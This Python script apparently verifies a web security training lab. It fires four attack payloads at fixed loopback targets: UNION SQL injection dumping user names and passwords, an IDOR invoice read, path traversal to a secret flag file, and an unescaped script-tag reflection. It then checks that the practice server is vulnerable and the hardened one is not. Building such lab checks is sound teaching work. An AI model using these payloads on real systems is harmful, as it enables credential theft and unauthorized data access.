"""Run the four exploits against the fixed loopback targets and report.

Contacts only the lab's fixed addresses; it accepts no host or port arguments.

  practice (:8086) must be vulnerable to all four.
  full also checks the hardened reference (:8087) blocks all four.

  python src/labs/vuln-web/verify_vuln.py --mode practice
  python src/labs/vuln-web/verify_vuln.py --mode full

Exit 0 = the targets behave as the lab expects, 1 = they do not.
"""

import argparse
import json
import sys
from urllib.error import HTTPError
from urllib.parse import quote
from urllib.request import urlopen

PRACTICE = "http://127.0.0.1:8086"
REFERENCE = "http://127.0.0.1:8087"


def get(base, path):
    try:
        with urlopen(base + path, timeout=5) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except HTTPError as err:  # 4xx/5xx are valid "blocked" responses, not failures
        return err.code, err.read().decode("utf-8", "replace")


def sqli_leaks_credentials(base):
    # UNION-based: append synthetic creds to the item search results.
    payload = quote("x%' UNION SELECT name, password FROM users --", safe="")
    try:
        _, body = get(base, "/search?q=" + payload)
    except Exception:
        return False
    return "SYNTHETIC-admin-token-7F3A" in body


def idor_reads_other_user(base):
    try:
        status, body = get(base, "/api/invoice?id=2")  # invoice 2 belongs to bob
    except Exception:
        return False
    return status == 200 and "bob" in body


def traversal_reaches_secret(base):
    payload = quote("../secret/flag.txt", safe="")
    try:
        status, body = get(base, "/files?name=" + payload)
    except Exception:
        return False
    return status == 200 and "SYNTHETIC-FLAG" in body


def reflects_unescaped(base):
    try:
        _, body = get(base, "/greet?name=" + quote("<script>x</script>", safe=""))
    except Exception:
        return False
    return "<script>x</script>" in body  # unescaped reflection


CHECKS = [
    ("SQL injection (UNION) leaks credentials", sqli_leaks_credentials),
    ("IDOR reads another user's invoice", idor_reads_other_user),
    ("Path traversal reaches secret/flag", traversal_reaches_secret),
    ("Reflected input is not escaped", reflects_unescaped),
]


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--mode", choices=("practice", "full"), default="practice")
    args = parser.parse_args()

    ok = True
    print("# practice target (:8086) — every exploit should SUCCEED")
    for label, check in CHECKS:
        vulnerable = check(PRACTICE)
        ok = ok and vulnerable
        print(f"  [{'VULN' if vulnerable else 'not vuln'}] {label}")

    if args.mode == "full":
        print("# hardened reference (:8087) — every exploit should FAIL")
        for label, check in CHECKS:
            vulnerable = check(REFERENCE)
            ok = ok and not vulnerable
            print(f"  [{'STILL VULN' if vulnerable else 'patched'}] {label}")

    print("PASS" if ok else "FAIL")
    sys.exit(0 if ok else 1)


if __name__ == "__main__":
    main()
